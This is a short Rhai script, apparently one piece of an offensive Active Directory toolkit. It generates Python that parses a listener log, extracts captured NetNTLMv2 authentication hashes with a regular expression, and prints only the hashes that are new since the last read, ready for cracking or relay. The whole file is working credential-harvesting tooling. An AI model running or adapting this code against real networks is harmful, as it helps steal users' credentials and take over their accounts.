// capture_read.rhai - collect captured NetNTLMv2 hashes from a listener log.
// args: panel capture_id [clear(1)]

let venv = "./data/ad_bridge";
let cid = args[1];
let clear = "1";
if args.len() > 2 && args[2] != "" { clear = args[2]; }
if cid == "" {
    return "ERROR usage: capture_read panel capture_id [clear]";
}
let b64_venv = internal_base64_encode(venv);
let b64_cid = internal_base64_encode(cid);
let b64_clear = internal_base64_encode(clear);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import sys, os, re, json, base64\nvenv, cid, clear = " + "_b64d(\"" + b64_venv + "\")" + ", " + "_b64d(\"" + b64_cid + "\")" + ", " + "_b64d(\"" + b64_clear + "\")" + "\nlogf = os.path.join(venv, cid + '.log')\nif not os.path.exists(logf):\n    print('CAPTURE_READ_ERR no log for ' + cid); sys.exit(0)\ndata = open(logf, errors='replace').read()\nhashes = []\nfor m in re.finditer(r'([A-Za-z0-9_.\\-\\\\\\\\]+)::([A-Za-z0-9_.\\-]+):([0-9a-fA-F]{16}):([0-9a-fA-F]{32,}):([0-9a-fA-F]{32,})', data):\n    hashes.append(':'.join(m.groups()))\nmarker = os.path.join(venv, cid + '.marker')\nseen = 0\nif os.path.exists(marker):\n    seen = int(open(marker).read().strip() or '0')\nnew = hashes[seen:]\nif clear == '1':\n    open(marker, 'w').write(str(len(hashes)))\nif new:\n    print('CAPTURE_READ_OK new=' + str(len(new)) + ' total=' + str(len(hashes)))\n    for h in new:\n        print(h)\nelse:\n    print('CAPTURE_READ_EMPTY total=' + str(len(hashes)) + ' (waiting for auth)')\n";
return internal_python_in_venv(venv, code);
